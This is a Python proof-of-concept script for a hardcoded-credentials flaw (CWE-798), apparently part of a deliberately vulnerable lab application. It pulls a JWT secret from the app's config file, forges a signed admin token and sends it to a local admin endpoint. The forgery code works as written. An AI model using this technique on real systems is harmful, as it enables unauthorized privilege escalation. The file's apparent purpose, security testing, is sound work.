"""PoC V10 - Hardcoded Credentials (CWE-798).

Read the hardcoded JWT secret straight from source, forge a *properly
signed* admin token, and use it. This works even against the V02 secure
verifier, because the signing key is public knowledge once committed.
"""
import os
import re
import sys

import jwt
import requests

BASE = os.environ.get("BASE_URL", "http://127.0.0.1:5000")
REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
CONFIG = os.path.join(REPO, "app", "config.py")


def extract_secret() -> str:
    src = open(CONFIG, encoding="utf-8").read()
    m = re.search(r'HARDCODED_JWT_SECRET\s*=\s*"([^"]+)"', src)
    return m.group(1)


def run(base: str = BASE) -> bool:
    secret = extract_secret()
    print(f"[V10] secret recovered from app/config.py: {secret!r}")
    token = jwt.encode({"sub": "3", "username": "attacker", "role": "admin"},
                       secret, algorithm="HS256")
    r = requests.get(f"{base}/api/admin",
                     headers={"Authorization": f"Bearer {token}"}, timeout=5)
    print(f"[V10] forged HS256 admin token accepted -> {r.status_code} {r.text.strip()}")
    status = requests.get(f"{base}/api/integration/status", timeout=5).json()
    print(f"[V10] integration status: {status}")
    ok = r.status_code == 200
    print(f"[V10] RESULT: {'VULNERABLE - secret in source enables forgery' if ok else 'mitigated'}")
    return ok


if __name__ == "__main__":
    sys.exit(0 if run() else 1)
